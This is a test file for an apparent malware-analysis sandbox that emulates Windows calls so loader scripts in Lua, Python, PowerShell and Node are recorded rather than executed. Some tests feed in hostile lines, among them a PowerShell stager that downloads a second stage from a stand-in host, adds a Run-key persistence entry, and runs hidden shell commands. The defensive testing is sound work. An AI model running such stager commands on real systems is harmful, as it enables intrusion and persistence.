"""Extended mode for scripts that bring their own interpreter: winmock runs Lua (LuaJIT via lupa) and Python with
their calls into Windows answered by one model; code they would run and bytes they write into other processes
become dumps, nothing native runs."""
from __future__ import annotations

import base64
import json
import sys
import zipfile
from pathlib import Path

import pytest

sys.path.insert(0, str(Path(__file__).parent))
from test_dynamic_runs import Wsl
from test_dynamic_scripts import env  # noqa: F401 - the fixture

from docutracex.dynamic import hardening, runs, trace

ROOT = Path(__file__).resolve().parent.parent


def _sample(name: str) -> bytes:
    with zipfile.ZipFile(ROOT / "samples" / "samples.zip") as z:
        return z.read(name, pwd=b"infected")


@pytest.fixture()
def wm(env, monkeypatch):  # noqa: F811 - pytest fixture imported above
    m = env / "images" / "dtx-sandbox-1.json"
    info = json.loads(m.read_text())
    info["tools"]["winmock"] = "2.8"
    m.write_text(json.dumps(info))
    monkeypatch.setitem(runs.PYTHON, "lua", sys.executable)
    monkeypatch.setitem(runs.PYTHON, "py", sys.executable)
    return env


def _run(env, data: bytes, name: str, **kw):  # noqa: F811 - the fixture's folder
    w = Wsl()
    r = runs.execute(data, name, run=w.run, popen=w.popen(env / "stub"), exe="wsl.exe", **kw)
    assert r["state"] == "done", (r["error"], r["stderr"][-1500:])
    zipped = base64.b64decode(r["result"].get("dropped_zip_b64") or "")
    return r, trace.build(r["result"], env / "t", zipped)


def test_kinds() -> None:
    assert runs.kind_of(b"local x = 1", "visor.lua") == "lua" and runs.kind_of(b"import os", "x.py") == "py"


def test_lua_hollowing_loader(wm) -> None:
    pytest.importorskip("lupa")
    r, t = _run(wm, _sample("other-scripts/sample_lua_ffi_hollow.lua"), "visor.lua")
    assert r["result"]["tool"] == "winmock" and any("winmock" in w for w in r["warnings"])
    apis = [c["api"] for c in t["calls"]]
    for a in ("c.GetConsoleWindow", "c.ShowWindow", "ffi.copy", "kernel32.CreateProcessW", "kernel32.VirtualAllocEx",
              "kernel32.WriteProcessMemory", "kernel32.ResumeThread"):
        assert a in apis, (a, apis)
    assert t["processes"][0]["command_line"].endswith("RegAsm.exe")
    pe = next(d for d in t["dumps"] if d["pe"])
    assert b"inert DocuTraceX hollowing payload" in (wm / "t" / "dumps" / pe["name"]).read_bytes()
    assert any("into another process (RegAsm.exe)" in h["text"] for h in t["highlights"])


def test_python_ctypes_loader(wm) -> None:
    _r, t = _run(wm, _sample("python/sample_py_ctypes_loader.py"), "sync.py")
    calls = {c["api"]: c for c in t["calls"]}
    assert calls["kernel32.CreateThread"]["note"] == "would run 4 bytes of code"
    assert calls["kernel32.WriteProcessMemory"]["args"][0] == "RegAsm.exe"
    srcs = {d["source"] for d in t["dumps"]}
    assert "code the script runs through kernel32.CreateThread" in srcs
    assert "bytes written into RegAsm.exe (WriteProcessMemory)" in srcs


def test_scripts_cannot_reach_the_system(tmp_path) -> None:
    """subprocess / os.system / sockets / files and Lua's os.execute / io.popen are recorded, not done."""
    import subprocess
    pytest.importorskip("lupa")
    wmpy = runs.WINMOCK
    (tmp_path / "o1").mkdir()
    (tmp_path / "s.py").write_text("import os, subprocess, socket\nos.system('calc.exe')\n"
                                   "try:\n    subprocess.run(['cmd', '/c', 'echo'])\nexcept PermissionError:\n    pass\n"
                                   "open(r'C:\\\\Users\\\\Public\\\\a.txt', 'w').write('factura')\n"
                                   "try:\n    socket.socket().connect(('192.0.2.1', 443))\nexcept OSError:\n    pass\n")
    subprocess.run([sys.executable, "-I", str(wmpy), "py", str(tmp_path / "s.py"), str(tmp_path / "o1")], check=True,
                   capture_output=True)
    ev = json.loads((tmp_path / "o1" / "events.json").read_text())["events"]
    ops = [(e["api"], e.get("op")) for e in ev]
    assert ("os.system", "process_create") in ops and ("subprocess", "process_create") in ops
    assert ("open/write", "file_write") in ops and ("socket.connect", "connect") in ops
    assert not Path(r"C:\Users\Public\a.txt").exists()
    (tmp_path / "o2").mkdir()
    (tmp_path / "s.lua").write_text("os.execute('calc.exe')\nlocal f = io.popen('whoami')\n"
                                    "local h = io.open('C:/x.vbs', 'w') h:write('WScript.Echo 1') h:close()\n")
    subprocess.run([sys.executable, "-I", str(wmpy), "lua", str(tmp_path / "s.lua"), str(tmp_path / "o2")], check=True,
                   capture_output=True)
    ev = json.loads((tmp_path / "o2" / "events.json").read_text())
    assert [e["api"] for e in ev["events"]][:3] == ["os.execute", "io.popen", "io.open"]
    assert ev["files"][0]["origin"] == "file written by the script: C:\\x.vbs"


def test_checks_report_winmock() -> None:
    from test_dynamic_hardening import HARDENED
    c = {x["id"]: x for x in hardening.judge(HARDENED + "\n@@xtools\nlupa 2.8\n")}
    assert c["tool:winmock"]["ok"] and c["tool:winmock"]["detail"] == "2.8"


def _pwsh() -> str | None:
    import os
    import shutil
    p = os.environ.get("WINMOCK_PWSH") or shutil.which("pwsh")
    return p if p and os.path.isfile(p) else None


def test_powershell_pinvoke_adapter(tmp_path, monkeypatch) -> None:
    """PowerShell's Add-Type [DllImport] externs and GetDelegateForFunctionPointer reach the same model."""
    pwsh = _pwsh()
    if not pwsh:
        pytest.skip("pwsh not available")
    from docutracex.dynamic import winmock
    monkeypatch.setenv("WINMOCK_PWSH", pwsh)
    src = tmp_path / "loader.ps1"
    src.write_bytes(_sample("powershell/sample_ps_pinvoke_loader.ps1"))
    out = tmp_path / "out"
    out.mkdir()
    win = winmock.Win(str(out))
    winmock.run_ps(win, str(src))
    win.save()
    apis = [e["api"] for e in win.events]
    for a in ("kernel32.VirtualAlloc", "kernel32.VirtualProtect", "kernel32.CreateThread", "kernel32.GetModuleHandleA",
              "kernel32.GetProcAddress", "kernel32.WinExec"):
        assert a in apis, (a, apis)
    run = next(e for e in win.events if e["api"] == "kernel32.WinExec")
    assert run["command_line"] == "cmd.exe /c start factura.exe"
    dump = next(f for f in win.files if "CreateThread" in f["origin"])
    data = (out / "files" / dump["arc"].split("/", 1)[1]).read_bytes()
    assert data[:2] == b"MZ" and b"Factura 2026-0187 inert stub" in data
    assert any(e["api"] == "powershell.output" and "Factura 2026-0187 done" in e["args"][0] for e in win.events)


def test_powershell_rewrite_of_externs() -> None:
    from docutracex.dynamic import winmock
    assert "class WinMockBridge" in winmock.WINMOCK_BRIDGE_CS and "Rewrite" in winmock.WINMOCK_BRIDGE_CS
    code = "$d = [System.Runtime.InteropServices.Marshal]::GetDelegateForFunctionPointer($p, [Func[int]])"
    assert winmock._PS_MARSHAL.sub("[WinMockBridge]::ForPointer", code).startswith("$d = [WinMockBridge]::ForPointer(")


def test_node_ffi_adapter(tmp_path) -> None:
    """koffi and ffi-napi calls of a Node script reach the same model."""
    import shutil
    if not shutil.which("node"):
        pytest.skip("node not available")
    from docutracex.dynamic import winmock
    src = tmp_path / "loader.js"
    src.write_bytes(_sample("javascript/sample_node_ffi_loader.js"))
    out = tmp_path / "out"
    out.mkdir()
    win = winmock.Win(str(out))
    winmock.run_node(win, str(src))
    apis = [e["api"] for e in win.events]
    for a in ("node.require", "kernel32.VirtualAlloc", "kernel32.RtlMoveMemory", "kernel32.CreateThread",
              "shell32.ShellExecuteA", "advapi32.RegSetKeyValueA"):
        assert a in apis, (a, apis)
    assert next(e for e in win.events if e["api"] == "shell32.ShellExecuteA")["command_line"] == \
        "open cmd.exe /c start factura.exe"
    dump = win.files[0]
    data = (out / "files" / dump["arc"].split("/", 1)[1]).read_bytes()
    assert data[:2] == b"MZ" and b"Factura 2026-0187 inert stub" in data
    assert any(e["api"] == "node.output" and "Factura 2026-0187 done" in e["args"][0] for e in win.events)


def test_powershell_recorders(tmp_path, monkeypatch) -> None:
    """A stager without P/Invoke: downloads, Start-Process, file writes, Run key, sleep, IEX layers and COM are
    logged by the recorders (own replacement for box-ps); written bytes are kept as dumps."""
    pwsh = _pwsh()
    if not pwsh:
        pytest.skip("pwsh not available")
    from docutracex.dynamic import winmock
    monkeypatch.setenv("WINMOCK_PWSH", pwsh)
    src = tmp_path / "dropper.ps1"
    src.write_bytes(_sample("powershell/sample_ps_dynamic_dropper.ps1") + (
        b"\r\n$wc = New-Object Net.WebClient; $null = $wc.DownloadString('https://cdn-update.example.net/s2.ps1')\r\n"
        b"IEX \"Set-ItemProperty -Path 'HKCU:\\Software\\Microsoft\\Windows\\CurrentVersion\\Run' -Name Fx -Value x.exe\"\r\n"
        b"Start-Sleep -Seconds 600\r\n(New-Object -ComObject WScript.Shell).Run('cmd /c whoami', 0)\r\n"))
    out = tmp_path / "out"
    out.mkdir()
    win = winmock.Win(str(out))
    winmock.run_ps(win, str(src))
    win.save()
    ev = {e["api"]: e for e in win.events}
    assert ev["powershell.Invoke-WebRequest"]["args"][0] == "https://factura-sync.example.net/pago.php"
    assert ev["powershell.Start-Process"]["args"][1] == "FACTURA20260187"
    assert ev["powershell.WebClient.DownloadString"]["args"][0] == "https://cdn-update.example.net/s2.ps1"
    assert ev["powershell.Set-ItemProperty"]["cat"] == "registry" and "powershell.Invoke-Expression" in ev
    assert ev["powershell.Start-Sleep"]["args"][0] == "600" and ev["powershell.WScript.Shell.Run"]["cat"] == "process"
    dump = next(f for f in win.files if "WriteAllBytes" in f["origin"])
    assert (out / "files" / dump["arc"].split("/", 1)[1]).read_bytes()[:2] == b"MZ"


def test_box_ps_comparison() -> None:
    import ast
    import re
    from pathlib import Path
    # inside.py runs inside the sandbox (not importable here): take the functions alone
    src = Path(__file__).resolve().parents[1] / "docutracex" / "dynamic" / "inside.py"
    fns = [n for n in ast.parse(src.read_text()).body if isinstance(n, ast.FunctionDef)
           and n.name in ("_any_user", "_ps_compare")]
    ns: dict = {"_re": re}
    exec(compile(ast.Module(fns, []), str(src), "exec"), ns)  # noqa: S102
    report = {"Actions": [{"BehaviorProps": {"uri": "https://factura-sync.example.net/pago.php"}},
                          {"BehaviorProps": {"processes": ["C:\\Temp\\upd.exe"]}}]}
    events = [{"api": "powershell.Invoke-WebRequest", "args": ["https://factura-sync.example.net/pago.php"]},
              {"api": "powershell.IO.File.WriteAllBytes", "args": ["C:\\Temp\\upd.exe", "133 bytes"]}]
    c = ns["_ps_compare"](report, events)
    assert c["both"] == ["c:\\temp\\upd.exe", "https://factura-sync.example.net/pago.php"]     # the written file too
    assert c["only_boxps"] == []
